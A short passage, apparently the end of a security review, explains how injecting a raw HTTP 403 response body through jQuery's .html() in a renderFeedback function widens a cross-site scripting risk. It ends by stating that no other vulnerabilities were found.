- **Explanation**: On an HTTP 403, the raw response body is passed to `renderFeedback`, which injects it via `.html()`. If any intermediary (proxy error page, API gateway) or attacker-influenced component controls the 403 body, arbitrary HTML/JS is executed in the victim's session. Combined with the XSS in `renderFeedback` above, this widens the injection surface.

_No other vulnerabilities found._
